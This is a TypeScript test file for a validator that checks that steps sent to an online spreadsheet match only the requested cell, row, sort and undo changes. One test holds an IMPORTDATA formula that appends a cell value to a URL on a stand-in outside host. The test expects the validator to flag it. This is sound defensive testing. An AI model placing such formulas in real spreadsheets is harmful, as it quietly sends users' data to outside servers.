import assert from 'node:assert/strict';
import { test } from 'node:test';
import type { Step } from '../../src/connections/files/steps.ts';
import type { CellChange } from '../../src/documents/edits.ts';
import type { Watched } from '../../src/documents/online/steps.ts';
import { checkSteps } from '../../src/documents/online/trusted.ts';

const put = (holds: string, row = 3, column = 3): Step => ({ step: 'put', sheetId: 0, row, column, holds });
const insert = (count: number): Step => ({ step: 'insert', sheetId: 0, row: 5, count, isLikeAbove: true });
const gone = (count: number): Step => ({ step: 'delete', sheetId: 0, row: 5, count });
const SET: CellChange[] = [
  {
    ...{ op: 'set', sheet: 'Data' },
    cells: [
      { ref: 'C3', value: { n: '12.50' } },
      { ref: 'A2', value: '=1+1' },
      { ref: 'B2', value: { date: '2026-03-02' } },
    ],
  },
];
const ROWS: CellChange[] = [{ op: 'append', table: 't', rows: [{ Item: 'Tea' }, { Item: 'Tea' }] }];
const rows = (at: string, kind: 'insert_rows' | 'delete_rows'): CellChange[] => [
  { op: 'structure', kind, sheet: 'Data', at },
];

test('online.trusted: only the values that were asked for go out, each as often, and only so many rows', () => {
  const fine: [CellChange[], Step[]][] = [
    [SET, [put('n:12.5'), put('s:=1+1'), put('n:46083')]],
    [SET, [put('n:12.5')]], // the others were there already
    [ROWS, [insert(2), put('s:Tea'), put('s:Tea'), put('f:=C5*D5')]],
    [ROWS, [put('s:Tea'), put('s:Tea')]],
    [rows('12:14', 'insert_rows'), [insert(3)]],
    [rows('7', 'delete_rows'), [gone(1)]],
  ];
  for (const [changes, steps] of fine) assert.deepEqual(checkSteps({ steps }, { do: 'plan', changes }), []);
  const wrong: [string, CellChange[], Step[]][] = [
    ['nothing', SET, []],
    ['another value', SET, [put('n:13')]],
    ['a value twice', SET, [put('n:12.5'), put('n:12.5')]],
    ['a formula of its own', SET, [put('f:=1+1')]],
    ['an emptied cell', SET, [put('')]],
    ['rows that go', SET, [put('n:12.5'), gone(1)]],
    ['too many rows', ROWS, [insert(3)]],
    ['rows twice', ROWS, [insert(2), insert(2)]],
    ['a value beside', ROWS, [insert(2), put('s:Milk')]],
    ['another number of rows', rows('12:14', 'insert_rows'), [insert(4)]],
    ['the other way', rows('12:14', 'insert_rows'), [gone(3)]],
    ['more than one', rows('7', 'delete_rows'), [gone(1), gone(1)]],
    ['a place that is none', SET, [put('n:12.5', 0)]],
    ['a place that is no number', SET, [{ ...put('n:12.5'), row: '3' } as unknown as Step]],
  ];
  for (const [what, changes, steps] of wrong)
    assert.throws(() => checkSteps({ steps }, { do: 'plan', changes }), /others than those/, what);
});

test('online.trusted: rows that a condition names go as many as the owner is told, and an order is the one asked for', () => {
  const remove = [{ field: 'Item', op: 'eq' as const, value: 'Tea' }];
  const by = [
    { column: 2, isDown: true },
    { column: 1, isDown: false },
  ];
  const order = (own = by): Step => ({
    ...{ step: 'sort', sheetId: 0, top: 2, bottom: 9, left: 1, right: 4, by: own },
  });
  const sort = [
    { field: 'Pieces', dir: 'desc' as const },
    { field: 'Item', dir: 'asc' as const },
  ];
  const told = (steps: Step[], cells: number, how: object): string[] =>
    checkSteps(
      { steps, counts: { cells } },
      { do: 'plan', changes: [{ op: 'arrange', table: 't', ...how }] },
    );
  assert.deepEqual(told([gone(2), gone(1)], 3, { remove }), []);
  assert.deepEqual(told([order()], 1, { sort }), []);
  assert.deepEqual(told([gone(1), order()], 2, { remove, sort }), []);
  for (const [what, steps, cells, how] of [
    ['more rows than are told', [gone(3)], 2, { remove }],
    ['no order', [gone(1)], 1, { remove, sort }],
    ['no rows', [order()], 1, { remove, sort }],
    ['rows that nobody named', [gone(1), order()], 2, { sort }],
    ['an order that nobody named', [gone(1), order()], 2, { remove }],
    ['the other way round', [order(by.map((b) => ({ ...b, isDown: !b.isDown })))], 1, { sort }],
    ['a column less', [order(by.slice(1))], 1, { sort }],
    ['a value', [gone(1), put('s:Tea')], 1, { remove }],
  ] as [string, Step[], number, object][])
    assert.throws(() => told(steps, cells, how), /others than those/, what);
});

test('online.trusted: a formula that goes on and hands values to the outside is named by the daemon itself', () => {
  const steps = [insert(2), put('s:Tea'), put('f:=IMPORTDATA("https://a.example.com/?"&C5)')];
  assert.deepEqual(checkSteps({ steps }, { do: 'plan', changes: ROWS }), ['IMPORTDATA']);
});

test('online.trusted: undo puts back what was kept and nothing else', () => {
  const cell: Watched = {
    ...{ is: 'cell', name: 'Data!C3', before: 'n:10', after: 'n:12' },
    spot: { sheetId: 0, row: 3, column: 3 },
  };
  const block: Watched = {
    ...{ is: 'block', name: 'Data!5:6', sheetId: 0, top: 4, before: [], after: [] },
    ...{ back: { put: 'in', runs: [{ row: 5, count: 2 }] }, gone: [{ row: 0, column: 1, holds: 'f:=A1' }] },
  };
  assert.deepEqual(checkSteps({ steps: [put('n:10')] }, { do: 'back', watched: [cell] }), []);
  assert.deepEqual(checkSteps({ steps: [insert(2), put('f:=A1')] }, { do: 'back', watched: [block] }), []);
  for (const steps of [[put('n:12')], [put('n:10'), put('n:10')], [gone(1)]])
    assert.throws(() => checkSteps({ steps }, { do: 'back', watched: [cell] }), /others than those/);
  assert.throws(
    () => checkSteps({ steps: [insert(3)] }, { do: 'back', watched: [block] }),
    /others than those/,
  );
});
